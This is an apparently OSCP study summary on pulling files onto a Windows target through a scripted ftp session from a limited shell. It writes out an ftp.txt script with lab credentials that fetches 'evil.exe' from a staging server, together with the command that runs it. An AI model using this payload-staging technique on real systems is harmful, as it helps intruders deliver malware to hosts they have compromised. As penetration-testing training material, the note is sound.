---
title: "FTP Transfers — OSCP Study Summary"
clip: pwk-078
tags:
  - oscp/pwk-video
  - oscp/ftp-transfers
---
# FTP Transfers — OSCP Study Summary

[← TFTP Transfers](077%20-%20TFTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [VBScript Transfers →](079%20-%20VBScript%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md)

**Search tags:** #oscp/clip/pwk-078 #oscp/bok/information-gathering/active #oscp/ftp-transfers

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- When a basic Windows shell cannot support prompts, `ftp -s:ftp.txt` feeds commands to the built-in FTP client from a script file.
- The file must connect to the server, provide approved credentials, select binary mode (`bin`), retrieve the exact filename, and exit; then verify the local file.
- FTP sends credentials and data without encryption. This is a lab fallback only when permitted; do not reuse the course’s `offsec`/`lab` credentials. File transfer is supporting practice, not a standalone BOK objective.

## Interpretation

- `-s:ftp.txt` avoids manual prompt entry, which can fail in a redirected shell; commands still need to match the server’s prompt sequence.
- `bin` requests binary transfer mode so executable bytes are not altered by text conversion.
- Credentials remain in plaintext in `ftp.txt`; use approved lab credentials and remove the script after transfer. Prefer a protected method when available.

## Exam workflow

1. Confirm FTP is authorized and available on both ends; configure the lab server and stage the exact file.
2. Create `ftp.txt` on Windows with `open`, username, password, `bin`, `GET`, and `bye` in the order expected by the server.
3. Run `ftp -s:ftp.txt` from the limited shell and inspect output for connection, login, and transfer success.
4. Use `dir evil.exe` to confirm receipt; compare size or hash where possible.
5. Remove the plaintext command file and use a protected alternative if credential confidentiality is required.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

Create `ftp.txt` on the authorized Windows lab target with the server-specific values. In the isolated lesson lab, its contents are:

```text
open 192.0.2.10
offsec
lab
bin
GET evil.exe
bye
```

Then run:

```cmd
ftp -s:ftp.txt
dir evil.exe
```

Replace `192.0.2.10` with the authorized lab server address and use approved credentials; `offsec`/`lab` are example-only values and must not be reused. The file stores credentials in plaintext.


## References

- [Microsoft `ftp` command](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [OffSec Body of Knowledge](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge)
- [Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)
- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← TFTP Transfers](077%20-%20TFTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [VBScript Transfers →](079%20-%20VBScript%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md)
